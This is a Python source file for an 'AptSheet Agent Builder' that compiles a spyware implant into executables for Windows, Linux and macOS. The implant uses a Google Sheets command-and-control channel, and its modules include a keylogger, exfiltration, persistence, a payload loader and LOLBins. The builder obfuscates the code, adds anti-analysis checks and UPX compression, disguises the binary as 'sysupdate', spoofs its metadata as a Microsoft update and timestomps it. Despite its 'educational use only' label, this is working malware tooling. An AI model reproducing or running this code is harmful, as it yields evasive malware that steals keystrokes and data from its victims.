"""
Agent compiler using PyInstaller
Creates standalone executables for Windows, Linux, macOS

EDUCATIONAL USE ONLY
"""
import os
import sys
import subprocess
import shutil
import hashlib
import json
from pathlib import Path
from datetime import datetime
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

try:
    import PyInstaller.__main__
    PYINSTALLER_AVAILABLE = True
except ImportError:
    PYINSTALLER_AVAILABLE = False
    print("[!] PyInstaller not installed: pip install pyinstaller")

from builder.obfuscator import obfuscate_agent_code, RUNTIME_CHECKS
from builder.metadata_spoofing import MetadataSpoofing, Timestomping


class AgentBuilder:
    """Builds standalone agent executables"""

    def __init__(self, config: dict = None):
        """
        Initialize builder

        config = {
            'master_sheet_id': '...',
            'credentials': '...',  # Base64 encoded credentials
            'obfuscation_level': 2,  # 1-3
            'add_upx': True,  # UPX compression
            'icon': 'path/to/icon.ico',  # Optional
            'name': 'agent',  # Output name
        }
        """
        self.config = config or {}
        self.build_dir = Path('build_output')
        self.build_dir.mkdir(exist_ok=True)

        if not PYINSTALLER_AVAILABLE:
            raise ImportError("PyInstaller required: pip install pyinstaller")

    def prepare_agent_code(self, template: str = 'standard') -> Path:
        """
        Prepare agent code for compilation

        Templates:
        - standard: Full agent with all features
        - minimal: Basic exfiltration only
        - stealthy: Maximum obfuscation
        """
        print(f"[*] Preparing agent code (template: {template})")

        # Read base agent
        agent_path = Path(__file__).parent.parent / 'agent' / 'agent.py'

        if not agent_path.exists():
            raise FileNotFoundError(f"Agent not found: {agent_path}")

        # Create modified version with embedded config
        modified_agent = self._embed_config(agent_path)

        # Apply obfuscation
        obfuscation_level = self.config.get('obfuscation_level', 2)
        obfuscated_path = self.build_dir / 'agent_obfuscated.py'

        obfuscate_agent_code(
            str(agent_path),
            str(obfuscated_path),
            level=obfuscation_level
        )

        print(f"[+] Agent code prepared: {obfuscated_path}")
        return obfuscated_path

    def _embed_config(self, agent_path: Path) -> str:
        """Embed configuration directly into agent code"""
        with open(agent_path, 'r') as f:
            code = f.read()

        # Add embedded config at the top
        config_block = f'''
# === EMBEDDED CONFIGURATION ===
# This configuration is baked into the binary
_EMBEDDED_CONFIG = {{
    'MASTER_SHEET_ID': {repr(self.config.get('master_sheet_id', ''))},
    'CREDENTIALS': {repr(self.config.get('credentials', ''))},
    'BUILD_ID': {repr(hashlib.md5(str(datetime.now()).encode()).hexdigest()[:8])},
    'BUILD_DATE': {repr(datetime.now().isoformat())},
}}

# Override config module
import sys
from types import ModuleType
_config_mod = ModuleType('config')
for key, value in _EMBEDDED_CONFIG.items():
    setattr(_config_mod, key, value)
sys.modules['config'] = _config_mod
# === END EMBEDDED CONFIGURATION ===

'''

        # Insert after imports
        lines = code.split('\n')
        import_end = 0
        for i, line in enumerate(lines):
            if line.strip() and not line.strip().startswith('#') and not line.strip().startswith('import') and not line.strip().startswith('from'):
                import_end = i
                break

        modified = '\n'.join(lines[:import_end]) + '\n' + config_block + '\n' + '\n'.join(lines[import_end:])
        return modified

    def build(self, platform: str = 'current', arch: str = 'x64') -> dict:
        """
        Build agent for target platform

        Args:
            platform: 'windows', 'linux', 'macos', or 'current'
            arch: 'x64' or 'x86'

        Returns:
            dict with build info
        """
        if platform == 'current':
            platform = sys.platform

        print(f"\n{'='*60}")
        print(f"Building Agent for {platform} ({arch})")
        print(f"{'='*60}\n")

        # Prepare code
        agent_code_path = self.prepare_agent_code()

        # Build output name
        build_name = self.config.get('name', 'agent')
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        output_name = f"{build_name}_{platform}_{arch}_{timestamp}"

        # PyInstaller options
        pyinstaller_args = [
            str(agent_code_path),
            '--onefile',  # Single executable
            '--noconsole' if platform == 'windows' else '--console',
            f'--name={output_name}',
            f'--distpath={self.build_dir / "dist"}',
            f'--workpath={self.build_dir / "work"}',
            f'--specpath={self.build_dir / "spec"}',
            '--clean',
        ]

        # Add icon if provided
        if self.config.get('icon') and platform == 'windows':
            pyinstaller_args.append(f'--icon={self.config["icon"]}')

        # Add hidden imports
        hidden_imports = [
            'gspread',
            'google.auth',
            'googleapiclient',
            'cryptography',
            'PIL',
            'pynput',
            # Agent modules (ensure they're included)
            'agent.registration',
            'agent.exfiltration',
            'agent.tasking',
            'agent.payload_loader',
            'agent.lolbins',
            'agent.obfuscation',
            'agent.persistence',
            'agent.self_update',
            'agent.modules.screenshot',
            'agent.modules.keylogger',
            # Common modules
            'common.config',
            'common.utils',
            'common.crypto',
            'common.sheet_manager',
        ]
        for module in hidden_imports:
            pyinstaller_args.append(f'--hidden-import={module}')

        # UPX compression (smaller binaries)
        if self.config.get('add_upx', True) and shutil.which('upx'):
            pyinstaller_args.append('--upx-dir=upx')
        else:
            pyinstaller_args.append('--noupx')

        # Windowed mode for stealth
        if self.config.get('stealth_mode', False):
            pyinstaller_args.extend([
                '--noconsole',
                '--noconfirm',
            ])

        # Run PyInstaller
        print("[*] Running PyInstaller...")
        print(f"    Command: {' '.join(pyinstaller_args)}\n")

        try:
            PyInstaller.__main__.run(pyinstaller_args)
        except Exception as e:
            print(f"[!] Build failed: {e}")
            return {'success': False, 'error': str(e)}

        # Get output file
        output_dir = self.build_dir / "dist"
        exe_extension = '.exe' if platform == 'windows' else ''
        output_file = output_dir / f"{output_name}{exe_extension}"

        if not output_file.exists():
            return {'success': False, 'error': 'Output file not found'}

        # Calculate hash
        with open(output_file, 'rb') as f:
            file_hash = hashlib.sha256(f.read()).hexdigest()

        # Get file size
        file_size = output_file.stat().st_size

        build_info = {
            'success': True,
            'output_file': str(output_file),
            'platform': platform,
            'arch': arch,
            'size': file_size,
            'size_mb': file_size / (1024 * 1024),
            'sha256': file_hash,
            'build_time': datetime.now().isoformat(),
            'config': self.config,
        }

        # Save build metadata
        metadata_file = output_dir / f"{output_name}.json"
        with open(metadata_file, 'w') as f:
            json.dump(build_info, f, indent=2)

        # Post-build processing
        self._post_build_processing(output_file, platform)

        print(f"\n{'='*60}")
        print(f"✅ BUILD SUCCESSFUL")
        print(f"{'='*60}")
        print(f"Output: {output_file}")
        print(f"Size: {build_info['size_mb']:.2f} MB")
        print(f"SHA256: {file_hash[:16]}...")
        print(f"Metadata: {metadata_file}")
        print(f"{'='*60}\n")

        return build_info

    def _post_build_processing(self, output_file: Path, platform: str):
        """Apply post-build stealth techniques"""
        try:
            # Apply metadata spoofing
            metadata_template = self.config.get('metadata_template', 'microsoft_update')
            if metadata_template:
                print(f"[*] Applying metadata spoofing: {metadata_template}")
                spoofer = MetadataSpoofing()
                spoofer.apply_metadata(str(output_file), template=metadata_template)

            # Apply timestomping
            if self.config.get('timestomp', True):
                print(f"[*] Applying timestomping...")
                if platform == 'windows':
                    Timestomping.match_windows_install(str(output_file))
                else:
                    Timestomping.stomp_old(str(output_file), days_old=365)

        except Exception as e:
            print(f"[!] Post-build processing warning: {e}")
            print(f"[*] Binary is still usable")

    def build_all_platforms(self) -> list:
        """Build for Windows, Linux, and macOS"""
        results = []

        platforms = ['windows', 'linux', 'darwin']

        for platform in platforms:
            print(f"\n🔨 Building for {platform}...")
            result = self.build(platform=platform)
            results.append(result)

        return results

    def cleanup(self):
        """Clean up build artifacts"""
        if self.build_dir.exists():
            shutil.rmtree(self.build_dir)
        print("[+] Build artifacts cleaned")


class StealthyBuilder(AgentBuilder):
    """Builder optimized for maximum stealth"""

    def __init__(self, config: dict = None):
        super().__init__(config)

        # Override config for maximum stealth
        self.config.update({
            'obfuscation_level': 3,
            'add_upx': True,
            'stealth_mode': True,
        })

    def add_anti_analysis(self, code: str) -> str:
        """Add anti-analysis techniques"""
        return RUNTIME_CHECKS + '\n' + code

    def prepare_agent_code(self, template: str = 'stealthy') -> Path:
        """Prepare maximally obfuscated agent"""
        base_path = super().prepare_agent_code(template)

        # Read obfuscated code
        with open(base_path, 'r') as f:
            code = f.read()

        # Add anti-analysis
        stealthy_code = self.add_anti_analysis(code)

        # Write back
        stealthy_path = self.build_dir / 'agent_stealthy.py'
        with open(stealthy_path, 'w') as f:
            f.write(stealthy_code)

        return stealthy_path


# Example usage
if __name__ == '__main__':
    print("=== AptSheet Agent Builder ===\n")

    if not PYINSTALLER_AVAILABLE:
        print("[!] Please install: pip install pyinstaller")
        sys.exit(1)

    # Example configuration
    config = {
        'master_sheet_id': '1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U',
        'obfuscation_level': 2,
        'name': 'sysupdate',  # Disguised name
        'add_upx': True,
    }

    # Create builder
    builder = AgentBuilder(config)

    print("[*] This will build the agent for the current platform")
    print("[*] For cross-platform builds, see the build CLI\n")

    # Build for current platform
    result = builder.build()

    if result['success']:
        print("\n[+] Build completed successfully!")
        print(f"[+] Binary location: {result['output_file']}")
        print(f"[+] Size: {result['size_mb']:.2f} MB")
        print(f"[+] SHA256: {result['sha256'][:32]}...")
    else:
        print(f"\n[!] Build failed: {result.get('error')}")

    print("\n[*] For production builds, use:")
    print("    python builder/build_cli.py")
